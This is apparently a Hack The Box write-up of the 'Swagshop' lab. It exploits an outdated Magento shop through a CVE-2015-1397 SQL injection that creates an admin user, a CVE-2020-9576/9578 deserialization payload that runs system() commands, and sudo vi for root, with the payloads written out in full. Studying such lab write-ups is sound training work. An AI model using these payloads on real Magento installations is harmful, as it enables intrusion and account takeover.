# HTB Swagshop

IP:10.129.229.138

nmap:
```
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 7.6p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 b6:55:2b:d2:4e:8f:a3:81:72:61:37:9a:12:f6:24:ec (RSA)
|   256 2e:30:00:7a:92:f0:89:30:59:c1:77:56:ad:51:c0:ba (ECDSA)
|_  256 4c:50:d5:f2:70:c5:fd:c4:b2:f0:bc:42:20:32:64:34 (ED25519)
80/tcp open  http    syn-ack ttl 63 Apache httpd 2.4.29 ((Ubuntu))
|_http-server-header: Apache/2.4.29 (Ubuntu)
|_http-title: Did not follow redirect to http://swagshop.htb/
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```


## Website

![](<images/Pasted image 20261223124522.png>)

the website looks like its a swagshop for HTB, I want to say this was the old look of the HTB swagshop but im not sure because I wasnt doing HTB back then, that being said doing some enumeration we can use wappalyzer to see that its running a EOL version of Magento.

![](<images/Pasted image 20261223125215.png>)


doing some research we can find that this version has a good amount of CVE's documented

![](<images/Pasted image 20261223125422.png>)

we can work down the list see which ones are present here and we can leverage.


## CVE-2015-1397

looking at some poc's available we can see that we first start by accessing the following address on the website

```
http://swagshop.htb/index.php/admin/Cms_Wysiwyg/directive/index/
```

![](<images/Pasted image 20261223125938.png>)

this exploit has a lot of moving parts but we can attempt to do it manually with burp.

first we want to intercept a request to the url and change it from a GET request  to a POST request.

![](<images/Pasted image 20261223131110.png>)

now that we have that in our repeater we can move to create our payload

first we need a Base64 encoded directive, from reading blogs and different payloads we can get this by B64 encoding the following string.

```
{{block type=Adminhtml/report_search_grid output=getCsvFile}}
```

thats going to be our directive and if Im reading this correctly this will go in our POST request the following way

```
___directive= e3tibG9jayB0eXBlPUFkbWluaHRtbC9yZXBvcnRfc2VhcmNoX2dyaWQgb3V0cHV0PWdldENzdkZpbGV9fQ
``` 


now we get the SQL payload, Im not the best at writing SQL payloads so I will borrow it from one of the POCs

```SQL
SET @SALT = 'rp';SET @PASS = CONCAT(MD5(CONCAT( @SALT , 'forme') ), CONCAT(':', @SALT ));INSERT INTO admin_user (firstname, lastname, email, username, password, created, lognum, reload_acl_flag, is_active, extra, rp_token, rp_token_created_at) VALUES ('Firstname', 'Lastname', 'email@example.com', 'Ezio', @PASS, NOW(), 0, 0, 1, NULL, NULL, NOW());INSERT INTO admin_role (parent_id, tree_level, sort_order, role_type, user_id, role_name) VALUES (1, 2, 0, 'U', (SELECT user_id FROM admin_user WHERE username = 'forme'), 'Firstname');
```

we can replace the $username and $password with what ever we want the admin user credentials to be. the rest of the values I don't think we need to fill them out so for the first run I am going to leave them blank and if it fails we can try to values on them and see if that fixes it

now we have to get the filter that is B64 encoded with our payload attached to it, same as before this filter is the same accross all POCs so we can borrow it from one of them and use it here

```
popularity[from]=0&popularity[to]=3&popularity[field_expr]=0);$query
```

doing this in the terminal is a little weird, if we echo everything, the command will strip all of the quotes inside the sql payload, and we dont want that, what we can do to get a round this is create the query as a variable in our terminal 

![](<images/Pasted image 20261223133105.png>)

we can then use printf or echo to base64 encoded 

![](<images/Pasted image 20261223133211.png>)

we can decode it quickly just to make sure it encoded properly and there is nothing missing in our payload

![](<images/Pasted image 20261223133255.png>)


encoded filter:
```
cG9wdWxhcml0eVtmcm9tXT0wJnBvcHVsYXJpdHlbdG9dPTMmcG9wdWxhcml0eVtmaWVsZF9leHBy
XT0wKTtTRVQgQFNBTFQgPSAncnAnOyBTRVQgQFBBU1MgPSBDT05DQVQoTUQ1KENPTkNBVCggQFNB
TFQgLCAnUGFzc3dvcmQxJykgKSwgQ09OQ0FUKCc6JywgQFNBTFQgKSk7IElOU0VSVCBJTlRPIGFk
bWluX3VzZXIgKGZpcnN0bmFtZSwgbGFzdG5hbWUsIGVtYWlsLCB1c2VybmFtZSwgcGFzc3dvcmQs
IGNyZWF0ZWQsIGxvZ251bSwgcmVsb2FkX2FjbF9mbGFnLCBpc19hY3RpdmUsIGV4dHJhLCBycF90
b2tlbiwgcnBfdG9rZW5fY3JlYXRlZF9hdCkgVkFMVUVTICgnRmlyc3RuYW1lJywgJ0xhc3RuYW1l
JywgJ2VtYWlsQGV4YW1wbGUuY29tJywgJ0V6aW8nLCBAUEFTUywgTk9XKCksIDAsIDAsIDEsIE5V
TEwsIE5VTEwsIE5PVygpKTsgSU5TRVJUIElOVE8gYWRtaW5fcm9sZSAocGFyZW50X2lkLCB0cmVl
X2xldmVsLCBzb3J0X29yZGVyLCByb2xlX3R5cGUsIHVzZXJfaWQsIHJvbGVfbmFtZSkgVkFMVUVT
ICgxLCAyLCAwLCAnVScsIChTRUxFQ1QgdXNlcl9pZCBGUk9NIGFkbWluX3VzZXIgV0hFUkUgdXNl
cm5hbWUgPSAnRXppbycpLCAnRmlyc3RuYW1lJyk7
```


now that we have everything we need we can go ahead and craft our post request, we also have to add at the end of our request 

```
forwarded=1
```

our request would look something like this 

![](<images/Pasted image 20261223134028.png>)


we can send it and look that we get a HTTP 200

![](<images/Pasted image 20261223134036.png>)


and we can test if our admin user is created and get in the admin panel

![](<images/Pasted image 20261223142009.png>)


now we can go back to the list of CVE's and pick another vulnerability. Given that this is a easy rated machines, the usually have us chain 1 to 2 exploit to gain initial foothold, since we already exploited and SQL injection vulnerability and also now that we have access the to the admin panel we can attempt to do CVE-2020-9576 / 9578


## CVE-2020-9576 / 9578

this exploit is a little bit more complicated and I dont fully understand it, we can pull an exploit from searchsploit and read it

```
payload = 'O:8:\"Zend_Log\":1:{s:11:\"\00*\00_writers\";a:2:{i:0;O:20:\"Zend_Log_Writer_Mail\":4:{s:16:' \
          '\"\00*\00_eventsToMail\";a:3:{i:0;s:11:\"EXTERMINATE\";i:1;s:12:\"EXTERMINATE!\";i:2;s:15:\"' \
          'EXTERMINATE!!!!\";}s:22:\"\00*\00_subjectPrependText\";N;s:10:\"\00*\00_layout\";O:23:\"'     \
          'Zend_Config_Writer_Yaml\":3:{s:15:\"\00*\00_yamlEncoder\";s:%d:\"%s\";s:17:\"\00*\00'     \
          '_loadedSection\";N;s:10:\"\00*\00_config\";O:13:\"Varien_Object\":1:{s:8:\"\00*\00_data\"' \
          ';s:%d:\"%s\";}}s:8:\"\00*\00_mail\";O:9:\"Zend_Mail\":0:{}}i:1;i:2;}}' % (len(php_function), php_function,
                                                                                     len(arg), arg)
```

the payload its self looks complicated, I think its doing some sort of deserialization of an object and injecting our code in it, I did notices that we need to get the install date from the web as well as we need to add the credentials we just created.

the install_date we can get it from a exposed xml file in /app/etc/local.xml

![](<images/Pasted image 20261223145046.png>)

then we modify the script add our creds and the date, and we can run it. the script I pulled from searchsploit has a built in line for poxies so we can have the exploit routed through burp so we can see what its doing, the code is not going to run straight our of the box, its a very outdated exploit, so I had AI help me debug it and fix it and now we can run it and see in burp what its doing

its a series of 5 requests, 

Request 1: all its doing is testing the connection

![](<images/Pasted image 20261223150059.png>)


Request 2: once it knows it can reach the website it moves to the log in request with our credentials that we created with the sql injection

![](<images/Pasted image 20261223150232.png>)

Request 3 and 4 are just the web redirect when succeful login, and redirect to the dashboard, nothing interesting

![](<images/Pasted image 20261223150526.png>)

![](<images/Pasted image 20261223150725.png>)

Request 5: The script requests the Orders chart from the dashboard's AJAX endpoint, using the form key to pass Magento's CSRF check. The response contains an image whose URL points to the tunnel action, with serialized chart data in ga and its signature in h. The script extracts the base URL, including its secret key, so that it can replace both parameters with its own payload.

![](<images/Pasted image 20261223151005.png>)

Request 6: The final request sends a malicious serialized object to the dashboard's tunnel action. Magento protects the ga parameter with an MD5 hash whose only secret is the installation date, which was exposed in /app/etc/local.xml. Knowing this value, an attacker can sign arbitrary data. Magento then passes the data to unserialize(), triggering a POP chain through Zend_Log, Zend_Log_Writer_Mail and Zend_Config_Writer_Yaml that calls system() with the our command.

and we get a shell as www-data and we move to privesc.


# Privesc

we can find the user in this box haris and grab the user flag from him

![](<images/Pasted image 20261223151427.png>)

now that we have the user flag we might not need to move laterally to the user to get root, I ran sudo -l on the www-data user and see that we can run vi as root, this is a quick win

![](<images/Pasted image 20261223152958.png>)


this is a super simple exploit, all we have to do is run sudo vi on any file inside /var/www/html/ and  using the !, allows us to run commands from inside vi.

```bash
sudo vi /var/www/html/test
```

once the vi opens all we have to do is run:

```bash
!/bin/bash
```

we drop back out as root and we can grab the flag

![](<images/Pasted image 20261223153217.png>)


